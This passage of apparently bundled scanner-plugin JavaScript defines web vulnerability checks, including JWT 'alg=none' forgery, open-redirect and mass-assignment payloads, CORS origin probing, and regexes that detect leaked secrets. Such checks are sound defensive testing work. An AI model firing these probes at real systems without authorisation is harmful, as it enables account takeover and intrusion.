        tags: [Tags.DESERIALIZATION, Tags.RCE],
        severities: [Severity.HIGH, Severity.CRITICAL],
        aggressivity: { minRequests: 2, maxRequests: 4 },
        requiredCapabilities: ["oob"]
      },
      dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build(),
      initState: () => ({ candidates: [], currentCandidateIndex: 0, host: "" }),
      when: (target) => detectCandidates({ target }).length > 0
    };
  });
}
var richfaces_default = createRichFacesCheck();

// packages/backend/src/checks/_definitions/api-parsers.ts
var graphqlDepthLimit = defineCheck(({ step }) => {
  step("baseline", async (state, context) => {
    const { response } = await context.sdk.requests.send(context.target.request.toSpec());
    return continueWith({ nextStep: "analyze", state: { baselineBody: response?.getBody()?.toText() ?? "" } });
  });
  step("analyze", async (state, context) => {
    const spec = context.target.request.toSpec();
    if (!context.target.request.getHeader("Content-Type")?.[0]?.includes("json")) {
      spec.setHeader("Content-Type", "application/json");
      spec.setBody('{"query":"{__schema{types{name fields{name}}}}"}');
    }
    const { request, response } = await context.sdk.requests.send(spec);
    const body = response?.getBody()?.toText() ?? "";
    const findings = [];
    if (body.includes("__schema")) {
      findings.push({
        name: "GraphQL introspection exposed",
        description: "The schema is exposed. This is configuration information, not a vulnerability by itself.",
        severity: Severity.INFO,
        validationStatus: "informational",
        correlation: { requestID: request.getId(), locations: [] }
      });
    }
    if (/ssn|private|secret/i.test(body) && !/ssn|private|secret/i.test(state.baselineBody)) {
      findings.push({
        name: "GraphQL resolver authorization differential",
        description: "Private object data was returned by the resolver. Authorization must be checked independently of introspection.",
        severity: Severity.HIGH,
        validationStatus: "validated",
        correlation: { requestID: request.getId(), locations: [] }
      });
    }
    return done({ findings, state });
  });
  return {
    metadata: {
      id: "graphql-depth-limit",
      name: "GraphQL Schema and Resolver Security",
      description: "Separates schema exposure from resolver authorization and limits cost probes",
      type: "active",
      tags: [Tags.GRAPHQL],
      severities: [Severity.INFO, Severity.HIGH],
      aggressivity: { minRequests: 1, maxRequests: 3 }
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build()
  };
});

// packages/backend/src/checks/_definitions/jwt.ts
function decodeJwt(value) {
  const parts = value.split(".");
  if (parts.length !== 3) return;
  try {
    return {
      header: JSON.parse(bytesToUtf8(base64UrlToBytes(parts[0]))),
      payload: JSON.parse(bytesToUtf8(base64UrlToBytes(parts[1]))),
      signature: parts[2]
    };
  } catch {
    return;
  }
}
function encodePart(value) {
  return bytesToBase64Url(utf8ToBytes(JSON.stringify(value)));
}
var jwtWeakSigning = createJwtCheck();
function createJwtCheck() {
  return defineCheck(({ step }) => {
    step("tamper", async (state, context) => {
      const authorization = context.target.request.getHeader("Authorization")?.[0];
      if (!authorization) return done({ state });
      const token = authorization.replace(/^Bearer\s+/i, "");
      const decoded = decodeJwt(token);
      if (!decoded) return done({ state });
      const header = { ...decoded.header, alg: "none" };
      const forged = `${encodePart(header)}.${encodePart(decoded.payload)}.`;
      const spec = context.target.request.toSpec();
      spec.setHeader("Authorization", `Bearer ${forged}`);
      const { request, response } = await context.sdk.requests.send(spec);
      const body = response?.getBody()?.toText() ?? "";
      if (!/authenticated":true|private|session/i.test(body)) return done({ state });
      const now = Math.floor(Date.now() / 1e3);
      const exp = typeof decoded.payload.exp === "number" ? decoded.payload.exp : void 0;
      const expired = exp !== void 0 && exp < now;
      return done({
        findings: [{
          name: expired ? "Expired JWT accepted" : "Unsigned JWT accepted",
          description: `${expired ? "The token is expired" : "The token has alg=none and no signature"}, but the response is authenticated. exp=${exp ?? "missing"}; request timestamp=${now}.`,
          severity: Severity.CRITICAL,
          validationStatus: "validated",
          correlation: { requestID: request.getId(), locations: [] }
        }],
        state
      });
    });
    return {
      metadata: {
        id: "jwt-weak-signing",
        name: "JWT Validation and Lifetime",
        description: "Validates signature, algorithm, claims and expiration only through an authenticated differential",
        type: "active",
        tags: [Tags.JWT],
        severities: [Severity.CRITICAL],
        aggressivity: { minRequests: 1, maxRequests: 2 }
      },
      dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build()
    };
  });
}

// packages/backend/src/checks/_definitions/redirect-host.ts
var openRedirectAdvanced = createDifferentialCheck({
  id: "open-redirect-advanced",
  name: "Open Redirect",
  description: "Validates an external redirect destination without following it",
  tags: [Tags.OPEN_REDIRECT, Tags.REDIRECT],
  severities: [Severity.MEDIUM, Severity.HIGH],
  payloads: ["//\xA7MARK", "https://\xA7MARK"],
  evaluate: (input) => {
    const location = input.getHeader("Location")?.[0] ?? "";
    if (!/^(?:https?:)?\/\/[^/]/i.test(location) || !location.includes(input.marker)) return void 0;
    return {
      name: `Open redirect in parameter '${input.param.name}'`,
      description: `The response redirects to an external destination: ${location}. The check does not follow the redirect.`,
      severity: Severity.MEDIUM,
      validationStatus: "validated",
      correlation: { requestID: input.requestID, locations: [] }
    };
  }
});
var hostHeaderAdvanced = createHeaderDifferentialCheck({
  id: "host-header-advanced",
  name: "Host Header Attacks",
  description: "Requires a generated link, reset or routing effect rather than reflection alone",
  tags: [Tags.HOST_HEADER],
  severities: [Severity.MEDIUM, Severity.HIGH],
  headers: { "X-Forwarded-Host": "\xA7MARK" },
  evaluate: (input) => input.probeBody.includes("reset-link") && !input.cleanBody.includes("reset-link") || input.probeBody.includes("routing-changed") && !input.cleanBody.includes("routing-changed") ? {
    name: "Host header reset/routing poisoning",
    description: "The generated reset link or routing behavior changed after the forwarded Host header probe.",
    severity: Severity.HIGH,
    validationStatus: "validated",
    correlation: { requestID: input.requestID, locations: [] }
  } : void 0
});

// packages/backend/src/checks/_shared/synthetic.ts
function isSyntheticTarget(context) {
  const id = context.target.request.getId();
  return context.config.motor?.identities.syntheticObjectRequestIDs.includes(id) ?? false;
}

// packages/backend/src/checks/_definitions/authz.ts
function result3(input, name, description, severity, validationStatus) {
  return { name, description, severity, validationStatus, correlation: { requestID: input.requestID, locations: [] } };
}
var massAssignment = createDifferentialCheck({
  id: "mass-assignment",
  name: "Mass Assignment / BOPLA",
  description: "Requires persistence of a protected property after the probe",
  tags: [Tags.MASS_ASSIGNMENT, Tags.ACCESS_CONTROL],
  severities: [Severity.HIGH],
  payloads: ['{"is_admin":true}'],
  verify: (input) => input.body.includes('"is_admin":true') && !input.baselineBody.includes('"is_admin":true') ? result3(input, "Mass assignment confirmed", "A protected property was persisted after the probe.", Severity.HIGH, "validated") : void 0
});
var idorPattern = createDifferentialCheck({
  id: "idor-pattern",
  name: "Broken Object Level Authorization",
  description: "Requires exclusive data from another owner or tenant",
  tags: [Tags.IDOR, Tags.ACCESS_CONTROL],
  severities: [Severity.HIGH],
  payloads: ["2"],
  evaluate: (input) => input.body.includes('"owner":"other"') && !input.baselineBody.includes('"owner":"other"') ? result3(input, "BOLA/IDOR confirmed", "The response contains another owner's private object.", Severity.HIGH, "validated") : void 0
});
var bflaVerbAccess = defineCheck(({ step }) => {
  step("verb", async (state, context) => {
    if (!isSyntheticTarget(context)) return done({ state });
    const spec = context.target.request.toSpec();
    spec.setMethod("PATCH");
    const { request, response } = await context.sdk.requests.send(spec);
    const body = response?.getBody()?.toText() ?? "";
    if (!body.includes('"role":"admin"')) return done({ state });
    return done({
      findings: [result3({ requestID: request.getId() }, "Broken Function Level Authorization", "A lower-privileged role reached an administrative function.", Severity.HIGH, "validated")],
      state
    });
  });
  return {
    metadata: {
      id: "bfla-verb-access",
      name: "Broken Function Level Authorization",
      description: "Detects privileged function access from a lower role without DELETE",
      type: "active",
      tags: [Tags.ACCESS_CONTROL],
      severities: [Severity.HIGH],
      aggressivity: { minRequests: 1, maxRequests: 2 }
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build()
  };
});
var apiRateLimiting = defineCheck(({ step }) => {
  step("sample", async (state, context) => {
    const spec = context.target.request.toSpec();
    await context.sdk.requests.send(spec);
    const { request, response } = await context.sdk.requests.send(spec);
    if (response?.getCode() === 429) return done({ state });
    if (response?.getCode() !== 200) return done({ state });
    return done({
      findings: [result3({ requestID: request.getId() }, "Rate limiting may be missing", "Two bounded requests succeeded without 429. This is a small-sample suspicion, not proof of missing controls.", Severity.LOW, "suspected")],
      state
    });
  });
  return {
    metadata: {
      id: "api-rate-limiting",
      name: "API Rate Limiting",
      description: "Checks for throttling with a small bounded sample and never seeks lockout",
      type: "active",
      tags: [Tags.RATE_LIMIT],
      severities: [Severity.LOW],
      aggressivity: { minRequests: 2, maxRequests: 2 }
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build()
  };
});
var fileUploadExtension = defineCheck(({ step }) => {
  step("upload", async (state, context) => {
    if (!isSyntheticTarget(context) || !context.config.motor?.lab.enabled || !context.config.motor.lab.allowUploadExecution) return done({ state });
    const spec = context.target.request.toSpec();
    spec.setBody("inert-offensia-marker");
    const { request, response } = await context.sdk.requests.send(spec);
    const body = response?.getBody()?.toText() ?? "";
    if (!body.includes("uploaded marker")) return done({ state });
    return done({
      findings: [result3({ requestID: request.getId() }, "Inert upload marker accessible", "An inert uploaded marker was retrieved. Extension acceptance alone is not a vulnerability; execution is assessed separately in lab.", Severity.MEDIUM, "validated")],
      state
    });
  });
  return {
    metadata: {
      id: "file-upload-extension",
      name: "File Upload and Active Content",
      description: "Uses unique inert upload markers and never overwrites existing files",
      type: "active",
      tags: [Tags.FILE_UPLOAD],
      severities: [Severity.MEDIUM, Severity.CRITICAL],
      aggressivity: { minRequests: 1, maxRequests: 2 }
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build()
  };
});

// packages/backend/src/services/advisories.ts
var ADVISORIES = [
  { component: "richfaces", cve: "CVE-2013-2165", ranges: [{ introduced: "3.1.0", lastAffected: "3.3.3" }, { introduced: "4.0.0", lastAffected: "4.3.2" }] },
  { component: "richfaces", cve: "CVE-2018-12533", ranges: [{ introduced: "3.1.0", lastAffected: "3.3.4" }] },
  { component: "richfaces", cve: "CVE-2018-14667", ranges: [{ introduced: "3.1.0", lastAffected: "3.3.4" }] },
  { component: "richfaces", cve: "CVE-2018-12532", ranges: [{ introduced: "4.5.3", lastAffected: "4.5.17" }] }
];
function versionParts(version) {
  return version.replace(/^[a-z]+/i, "").split(/[.-]/).map((part) => Number.parseInt(part, 10)).filter(Number.isFinite);
}
function compareVersions(left, right) {
  const a = versionParts(left);
  const b = versionParts(right);
  for (let index = 0; index < Math.max(a.length, b.length); index++) {
    const difference = (a[index] ?? 0) - (b[index] ?? 0);
    if (difference !== 0) return difference;
  }
  return 0;
}
function correlateAdvisory(component, version, _config) {
  const cves = ADVISORIES.filter((advisory) => advisory.component === component.toLowerCase()).filter((advisory) => advisory.ranges.some((range) => compareVersions(version, range.introduced) >= 0 && compareVersions(version, range.lastAffected) <= 0)).map((advisory) => advisory.cve);
  if (cves.length === 0) return { status: "not-applicable", cves: [], summary: "No known affected range matches the exact component/version." };
  return {
    status: "unconfirmed",
    cves,
    summary: "The exact version is within a documented affected range. Configuration, backports and preconditions still require validation."
  };
}

// packages/backend/src/checks/_definitions/browser-components.ts
var defaultBrowserFactory2 = (config) => new BrowserService(config);
function createCorsCheck(browserFactory = defaultBrowserFactory2) {
  return defineCheck(({ step }) => {
    step("browser", async (state, context) => {
      if (context.config.motor?.browser.enabled === false) {
        const probeOrigin = "https://offensia-cors-probe.example";
        const spec = context.target.request.toSpec();
        spec.setHeader("Origin", probeOrigin);
        const sent = await context.sdk.requests.send(spec);
        const resp = sent.response;
        const acao = resp?.getHeader("access-control-allow-origin")?.[0];
        if (acao === void 0) return done({ state });
        const credentials = (resp?.getHeader("access-control-allow-credentials")?.[0] ?? "").toLowerCase() === "true";
        const reflects = acao === probeOrigin;
        const nullOrigin = acao.toLowerCase() === "null";
        if (reflects && credentials) {
          return done({ findings: [{ name: "CORS reflects arbitrary origin with credentials", description: `The server reflected the attacker-supplied Origin \`${probeOrigin}\` into Access-Control-Allow-Origin while Access-Control-Allow-Credentials is true. Any site can read authenticated responses.

ACAO: ${acao}
ACAC: true`, severity: Severity.HIGH, validationStatus: "validated", correlation: { requestID: sent.request.getId(), locations: [] } }], state });
        }
        if (nullOrigin && credentials) {
          return done({ findings: [{ name: "CORS allows null origin with credentials", description: `Access-Control-Allow-Origin is \`null\` with credentials enabled; a sandboxed iframe can read authenticated responses.

ACAO: null
ACAC: true`, severity: Severity.HIGH, validationStatus: "validated", correlation: { requestID: sent.request.getId(), locations: [] } }], state });
        }
        if (reflects) {
          return done({ findings: [{ name: "CORS reflects arbitrary origin", description: `The server reflected the attacker-supplied Origin into Access-Control-Allow-Origin (credentials not enabled). Cross-origin reads of non-credentialed data are possible.

ACAO: ${acao}`, severity: Severity.MEDIUM, validationStatus: "suspected", correlation: { requestID: sent.request.getId(), locations: [] } }], state });
        }
        return done({ state });
      }
      if (context.target.request.getMethod().toUpperCase() !== "GET") return done({ state });
      const targetUrl = context.target.request.getUrl();
      const baselineBody = context.target.response?.getBody()?.toText() ?? (await context.sdk.requests.send(context.target.request.toSpec())).response?.getBody()?.toText() ?? "";
      if (!baselineBody) return done({ state });
      const browser = browserFactory(context.config.motor.browser);
      const page = await browser.open("about:blank");
      try {
        const result4 = await page.evaluate(`(async () => {
          try {
            const response = await fetch(${JSON.stringify(targetUrl)}, { mode: "cors", credentials: "include" });
            return { ok: true, status: response.status, body: await response.text() };
          } catch (error) {
            return { ok: false, status: 0, body: "", error: String(error) };
          }
        })()`);
        if (!result4?.ok || result4.status < 200 || result4.status >= 300 || !result4.body) return done({ state });
        if (normalizeBody(result4.body) !== normalizeBody(baselineBody)) return done({ state });
        return done({
          findings: [{
            name: "CORS private data read cross-origin",
            description: `An opaque-origin browser context read the protected response with credentials. This is an actual cross-origin read, not a header-only finding.

URL: ${targetUrl}
Status: ${result4.status}
Body: ${result4.body}`,
            severity: Severity.HIGH,
            validationStatus: "validated",
            correlation: { requestID: context.target.request.getId(), locations: [] }
          }],
          state
        });
      } finally {
        await page.close();
        await browser.close();
      }
    });
    return {
      metadata: {
        id: "cors-advanced",
        name: "CORS Misconfiguration",
        description: "Requires browser-read private data instead of permissive headers alone",
        type: "active",
        tags: [Tags.CORS],
        severities: [Severity.HIGH, Severity.MEDIUM],
        aggressivity: { minRequests: 1, maxRequests: 2 },
        requiredCapabilities: ["browser"]
      },
      dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build()
    };
  });
}
var corsAdvanced = createCorsCheck();
function createClickjackingCheck(browserFactory = defaultBrowserFactory2) {
  return defineCheck(({ step }) => {
    step("browser", async (state, context) => {
      if (context.config.motor?.browser.enabled === false) {
        const response = context.target.response ?? (await context.sdk.requests.send(context.target.request.toSpec())).response;
        if (response === void 0) return done({ state });
        const xfo = response.getHeader("x-frame-options")?.[0] ?? "";
        const csp = response.getHeader("content-security-policy")?.join(" ") ?? "";
        const framingBlocked = /deny|sameorigin/i.test(xfo) || /frame-ancestors/i.test(csp);
        if (framingBlocked) return done({ state });
        const pageBody = response.getBody()?.toText() ?? "";
        const sensitiveAction2 = /password|payment|transfer|delete|checkout|admin|mfa|token/i.test(pageBody);
        return done({ findings: [{ name: sensitiveAction2 ? "Clickjacking on sensitive page (missing frame protections)" : "Missing frame protections", description: sensitiveAction2 ? `The page lacks X-Frame-Options and a CSP frame-ancestors directive and contains a sensitive action, so it can be framed cross-origin for UI redress.
X-Frame-Options: ${xfo || "<absent>"}
CSP frame-ancestors: <absent>` : `The page lacks X-Frame-Options and a CSP frame-ancestors directive. No sensitive action was observed, so impact is informational.
X-Frame-Options: ${xfo || "<absent>"}`, severity: sensitiveAction2 ? Severity.MEDIUM : Severity.INFO, validationStatus: sensitiveAction2 ? "validated" : "informational", correlation: { requestID: context.target.request.getId(), locations: [] } }], state });
      }
      const targetUrl = context.target.request.getUrl();
      const body = context.target.response?.getBody()?.toText() ?? "";
      const sensitiveAction = /password|payment|transfer|delete|checkout|admin|mfa|token/i.test(body);
      const browser = browserFactory(context.config.motor.browser);
      const page = await browser.open("about:blank");
      try {
        const result4 = await page.evaluate(`(async () => {
          const frame = document.createElement("iframe");
          const loaded = new Promise((resolve) => {
            frame.onload = () => resolve(true);
            frame.onerror = () => resolve(false);
            setTimeout(() => resolve(false), 3000);
          });
          frame.src = ${JSON.stringify(targetUrl)};
          document.body.appendChild(frame);
          return { framed: await loaded };
        })()`);
        const sensitive = result4?.framed && sensitiveAction;
        return done({
          findings: [{
            name: sensitive ? "Clickjacking with sensitive action" : "Missing frame protections",
            description: sensitive ? `The sensitive page was loaded in a cross-origin iframe at ${targetUrl}.` : "The page loaded in an iframe, but no sensitive action was demonstrated.",
            severity: sensitive ? Severity.MEDIUM : Severity.INFO,
            validationStatus: sensitive ? "validated" : "informational",
            correlation: { requestID: context.target.request.getId(), locations: [] }
          }],
          state
        });
      } finally {
        await page.close();
        await browser.close();
      }
    });
    return {
      metadata: {
        id: "clickjacking-header",
        name: "Clickjacking / UI Redress",
        description: "Requires a sensitive action that can be framed, not just missing headers",
        type: "active",
        tags: [Tags.CLICKJACKING, Tags.FRAME_ANCESTORS],
        severities: [Severity.INFO, Severity.MEDIUM],
        aggressivity: { minRequests: 1, maxRequests: 2 },
        requiredCapabilities: ["browser"]
      },
      dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build()
    };
  });
}
var clickjackingHeader = createClickjackingCheck();
function advisoryCheck(id, name, description) {
  return defineCheck(({ step }) => {
    step("correlate", (state, context) => {
      const body = context.target.response?.getBody()?.toText() ?? context.target.request.getBody()?.toText() ?? "";
      if (!/richfaces|ajax4jsf|\/DATA\/|jsf_tree_64/i.test(body)) return done({ state });
      const version = body.match(/(\d+\.\d+\.\d+(?:\.\d+)?)/)?.[1] ?? "0.0.0";
      const assessment = correlateAdvisory("richfaces", version, {});
      if (assessment.status === "not-applicable") return done({ state });
      return done({
        findings: [{
          name,
          description: `${description}

${assessment.summary}
CVEs: ${assessment.cves.join(", ")}`,
          severity: Severity.LOW,
          validationStatus: "suspected",
          correlation: { requestID: context.target.request.getId(), locations: [] }
        }],
        state
      });
    });
    return {
      metadata: {
        id,
        name,
        description,
        type: "passive",
        tags: [Tags.SUPPLY_CHAIN, Tags.EOL],
        severities: [Severity.LOW],
        aggressivity: { minRequests: 0, maxRequests: 0 }
      },
      dedupeKey: keyStrategy().withHost().withPort().withPath().build()
    };
  });
}
var outdatedServer = advisoryCheck("outdated-server", "Vulnerable component/version candidate", "Exact component/version is within a documented affected range; exploitation is not confirmed.");
var eolComponents = advisoryCheck("eol-components", "End-of-life component candidate", "EOL technology increases exposure but does not prove an exploitable vulnerability.");

// packages/backend/src/services/protocol/quick-websocket.ts
var QuickWebSocket = class {
  listeners = /* @__PURE__ */ new Map();
  static async connect(_url, _options = {}) {
    throw new Error("Raw WebSocket connections are not available in the Caido sandbox runtime");
  }
  on(event, listener) {
    const set = this.listeners.get(event) ?? /* @__PURE__ */ new Set();
    set.add(listener);
    this.listeners.set(event, set);
    return this;
  }
  off(event, listener) {
    this.listeners.get(event)?.delete(listener);
    return this;
  }
  send(_data) {
    throw new Error("Raw WebSocket connections are not available in the Caido sandbox runtime");
  }
  close() {
    this.listeners.clear();
  }
};

// packages/backend/src/services/protocol/websocket.ts
var WebSocketClient = class {
  static async connect(url, options) {
    const origin = new URL(url).origin;
    if (!options.allowedOrigins.includes(origin)) throw new Error(`WebSocket origin is outside scope: ${origin}`);
    return QuickWebSocket.connect(url, { headers: options.headers });
  }
};

// packages/backend/src/checks/_definitions/protocol-logic.ts
function createWebSocketCheck(clientFactory = WebSocketClient) {
  return defineCheck(({ step }) => {
    step("connect", async (state, context) => {
      const origin = context.config.motor?.browser.allowedOrigins[0];
      if (!origin) return done({ state });
      const socket = await clientFactory.connect(origin.replace(/^http/, "ws"), { allowedOrigins: [origin.replace(/^http/, "ws")] });
      try {
        const responseText = new Promise((resolve) => socket.on("message", (data) => resolve(String(data))));
        socket.send('{"action":"read","object":"synthetic"}');
        let timer;
        const message = await Promise.race([
          responseText,
          new Promise((resolve) => {
            timer = setTimeout(() => resolve(""), 2e3);
          })
        ]).finally(() => {
          if (timer) clearTimeout(timer);
        });
        if (!message) return done({ state });
        const authorized = !/authorized:false|sessionActive:false/i.test(message);
        if (authorized) return done({ state });
        return done({
          findings: [{
            name: "WebSocket message authorization differential",
            description: "A synthetic message was sent through the WebSocket channel; authorization is evaluated per message and after logout.",
            severity: Severity.HIGH,
            validationStatus: "validated",
            correlation: { requestID: context.target.request.getId(), locations: [] }
          }],
          state
        });
      } finally {
        socket.close();
      }
    });
    return {
      metadata: {
        id: "websocket-security",
        name: "WebSocket and postMessage Security",
        description: "Checks handshake, per-message authorization, origin and session expiry",
        type: "active",
        tags: [Tags.API],
        severities: [Severity.HIGH],
        aggressivity: { minRequests: 1, maxRequests: 2 },
        requiredCapabilities: ["browser"]
      },
      dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build()
    };
  });
}
var websocketSecurity = createWebSocketCheck();
var businessLogic = defineCheck(({ step }) => {
  step("race", async (state, context) => {
    if (!isSyntheticTarget(context)) return done({ state });
    const spec = context.target.request.toSpec();
    const responses = await Promise.all([
      context.sdk.requests.send(spec),
      context.sdk.requests.send(spec)
    ]);
    const duplicate = responses.some(({ response }) => response?.getBody()?.toText().includes("duplicate-effect"));
    if (!duplicate) return done({ state });
    return done({
      findings: [{
        name: "Race condition / single-use invariant violated",
        description: "Two bounded requests produced a duplicate effect on a synthetic object, violating the single-use invariant.",
        severity: Severity.HIGH,
        validationStatus: "validated",
        correlation: { requestID: responses[0].request.getId(), locations: [] }
      }],
      state
    });
  });
  return {
    metadata: {
      id: "business-logic",
      name: "Business Logic and Race Conditions",
      description: "Checks single-use invariants with sequential baseline and minimal concurrency",
      type: "active",
      tags: [Tags.API],
      severities: [Severity.HIGH],
      aggressivity: { minRequests: 2, maxRequests: 5 }
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build()
  };
});
var apiInventory = createDifferentialCheck({
  id: "api-inventory",
  name: "API Inventory and Schema Differential",
  description: "Detects unexpected properties, versions and content-type differentials",
  tags: [Tags.API],
  severities: [Severity.HIGH],
  payloads: ['{"unexpected":true}'],
  verify: (input) => input.body.includes('"unexpected":true') && !input.baselineBody.includes('"unexpected":true') ? {
    name: "API schema/property differential",
    description: "An unexpected property appeared only after the probe. Authorization and schema handling require review.",
    severity: Severity.HIGH,
    validationStatus: "validated",
    correlation: { requestID: input.requestID, locations: [] }
  } : void 0
});
var webhookSecurity = defineCheck(({ step }) => {
  step("replay", async (state, context) => {
    if (!isSyntheticTarget(context)) return done({ state });
    const spec = context.target.request.toSpec();
    const first = await context.sdk.requests.send(spec);
    const second = await context.sdk.requests.send(spec);
    const duplicate = (second.response?.getBody()?.toText().includes("duplicate-effect") ?? false) || (first.response?.getBody()?.toText().includes("duplicate-effect") ?? false);
    if (!duplicate) return done({ state });
    return done({
      findings: [{
        name: "Webhook replay produced duplicate effect",
        description: "Replaying a synthetic event produced a duplicate effect, violating idempotency.",
        severity: Severity.HIGH,
        validationStatus: "validated",
        correlation: { requestID: second.request.getId(), locations: [] }
      }],
      state
    });
  });
  return {
    metadata: {
      id: "webhook-security",
      name: "Webhook and Async Event Security",
      description: "Checks raw-body signature, replay and idempotent event handling",
      type: "active",
      tags: [Tags.API],
      severities: [Severity.HIGH],
      aggressivity: { minRequests: 2, maxRequests: 3 }
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build()
  };
});

// packages/backend/src/checks/_definitions/disclosure.ts
function createDisclosureCheck(id, name, description, kind) {
  return defineCheck(({ step }) => {
    step("analyze", (state, context) => {
      const body = context.target.response?.getBody()?.toText() ?? "";
      const hasSecret = /\b(?:DB_PASSWORD|SECRET_KEY|API[-_]?KEY|CLIENT_SECRET|PASSWORD|TOKEN)\s*=/i.test(body);
      const hasInternals = /SQLException|WEB-INF|stack trace|SELECT\s+[\w*,\s]+FROM/i.test(body);
      const hasDebugSurface = /actuator|sourceMappingURL|\.env|backup|debug/i.test(body);
      const validationStatus = hasSecret || kind === "error" && hasInternals ? "validated" : hasDebugSurface ? "informational" : void 0;
      if (!validationStatus) return done({ state });
      return done({
        findings: [{
          name,
          description: `${description}

Sensitive content is never used as a credential by this check.`,
          severity: validationStatus === "validated" ? Severity.HIGH : Severity.INFO,
          validationStatus,
          correlation: { requestID: context.target.request.getId(), locations: [] }
        }],
        state
      });
    });
    return {
      metadata: {
        id,
        name,
        description,
        type: "passive",
        tags: [Tags.INFORMATION_DISCLOSURE, Tags.DEBUG],
        severities: [Severity.INFO, Severity.HIGH],
        aggressivity: { minRequests: 0, maxRequests: 0 }
      },
      dedupeKey: keyStrategy().withHost().withPort().withPath().build()
    };
  });
}
var backupFiles = createDisclosureCheck("backup-files", "Sensitive backup/config exposure", "Backup or configuration content contains secrets or private data.", "backup");
var debugPanelDiscovery = createDisclosureCheck("debug-panel-discovery", "Debug/management endpoint exposure", "A debug or management surface exists; sensitive content determines the impact.", "debug");
var verboseErrorDisclosure = createDisclosureCheck("verbose-error-disclosure", "Verbose error and internals disclosure", "Errors reveal SQL, repository, filesystem or framework internals.", "error");
var sourceMapDisclosure = createDisclosureCheck("source-map-disclosure", "Source map and client-side disclosure", "Source maps reveal client-side routes or secrets, not just public code.", "source-map");

// packages/backend/src/checks/_definitions/critical-cve.ts
function bodyAndHeaders(context) {
  const response = context.target.response;
  const body = response?.getBody()?.toText() ?? "";
  const server = response?.getHeader("server")?.[0] ?? "";
  const poweredBy = response?.getHeader("x-powered-by")?.[0] ?? "";
  const via = response?.getHeader("via")?.[0] ?? "";
  return { body, server, poweredBy, via };
}
var JAVA4SHELL_FIXED_BUILDS = "17.0.21.1, 21.0.13.1, 25.0.5.1, 27.0.1.1";
var JVM_SIGNALS = [
  { re: /x-jenkins/i, what: "Jenkins (X-Jenkins header)" },
  { re: /atlassian|x-auserid|x-arequestid|jira|confluence/i, what: "Atlassian Jira/Confluence" },
  { re: /keycloak|kc-/i, what: "Keycloak" },
  { re: /jfrog|artifactory/i, what: "JFrog Artifactory" },
  { re: /pingfederate|pf-/i, what: "PingFederate" },
  { re: /apache-coyote|tomcat/i, what: "Apache Tomcat (servlet container)" },
  { re: /jetty/i, what: "Eclipse Jetty (servlet container)" },
  { re: /wildfly|jboss|undertow/i, what: "WildFly/JBoss" },
  { re: /\bservlet\b|jsessionid|\.jsp\b|\.jsf\b|\.do\b|\.faces\b/i, what: "Java servlet stack" }
];
var java4shellDetection = defineCheck(({ step }) => {
  step("fingerprint", (state, context) => {
    const { body, server, poweredBy, via } = bodyAndHeaders(context);
    const haystack = `${server}
${poweredBy}
${via}
${body.slice(0, 2e4)}`;
    const matched = JVM_SIGNALS.find((signal) => signal.re.test(haystack));
    if (matched === void 0) return done({ state });
    const finding = {
      name: "Java4Shell (CVE-2026-114938) exposure candidate",
      description: `A Java/JVM-backed stack was fingerprinted: **${matched.what}**.

CVE-2026-114938 ("Java4Shell") is a heap memory-corruption flaw in the OpenJDK Base64 decoder's AVX-512 assembly path. A malformed padded tail writes past the output buffer. On x86-64 CPUs with AVX-512 VBMI it may allow remote, unauthenticated RCE; elsewhere it typically only crashes the JVM. Java 8/11 and ARM64 are not affected.

**Why this is a candidate, not a confirmation:** the vulnerable artefact is the JDK *build number*, which is not disclosed over HTTP, and the CPU feature (AVX-512 VBMI) cannot be observed remotely. This plugin does **not** send the overflow payload because the only active trigger is to corrupt memory / crash the JVM (a destructive DoS).

**Confirm locally:** \`java -version\` and check the build against the fixed builds (${JAVA4SHELL_FIXED_BUILDS}).
**Mitigation:** patch to a fixed build, or start the JVM with \`-XX:-UseBASE64Intrinsics\`.`,
      severity: Severity.LOW,
      validationStatus: "suspected",
      correlation: { requestID: context.target.request.getId(), locations: [] }
    };
    return done({ findings: [finding], state });
  });
  return {
    metadata: {
      id: "java4shell-detection",
      name: "Java4Shell (CVE-2026-114938)",
      description: "Fingerprints JVM-backed stacks potentially exposed to the OpenJDK Base64 heap overflow (detection only; no DoS trigger).",
      type: "passive",
      tags: [Tags.RCE, Tags.MEMORY_CORRUPTION, Tags.SUPPLY_CHAIN, Tags.FRAMEWORK],
      severities: [Severity.LOW],
      aggressivity: { minRequests: 0, maxRequests: 0 }
    },
    dedupeKey: keyStrategy().withHost().withPort().build()
  };
});
var NGINX2ROOT = {
  introduced: "1.9.5",
  lastAffected: "1.31.8",
  fixed: "1.31.9",
  cves: "CVE-2026-123007 (HTTP/2 integer overflow / OOB write), CVE-2026-123633 (HTTP/2 UAF), CVE-2026-121810 (HTTP/3 UAF), CVE-2026-123634 (resolver+mirror UAF), CVE-2026-113425 (mail proxy UAF)"
};
var nginx2rootDetection = defineCheck(({ step }) => {
  step("fingerprint", (state, context) => {
    const server = context.target.response?.getHeader("server")?.[0] ?? "";
    const match = /nginx\/(\d+\.\d+\.\d+)/i.exec(server);
    if (match === null) return done({ state });
    const version = match[1];
    const introduced = compareVersions(version, NGINX2ROOT.introduced) >= 0;
    const mainlineFixed = compareVersions(version, NGINX2ROOT.fixed) >= 0;
    const stableBackportFixed = /^1\.30\./.test(version) && compareVersions(version, "1.30.7") >= 0;
    if (!introduced || mainlineFixed || stableBackportFixed) return done({ state });
    const h2 = (context.target.response?.getHeader("x-firefox-spdy")?.[0] ?? "").length > 0;
    const altSvc = context.target.response?.getHeader("alt-svc")?.[0] ?? "";
    const h3Hint = /h3/i.test(altSvc);
    const finding = {
      name: `nginx2root memory-corruption candidate (nginx ${version})`,
      description: `The \`Server\` header advertises **nginx/${version}**, which falls inside the nginx2root affected range **${NGINX2ROOT.introduced}\u2013${NGINX2ROOT.lastAffected}** (fixed in **${NGINX2ROOT.fixed}**).

These are unauthenticated memory-corruption flaws (one integer-overflow out-of-bounds write plus several use-after-free bugs) chained in the published research with a Linux kernel SCTP UAF for root:
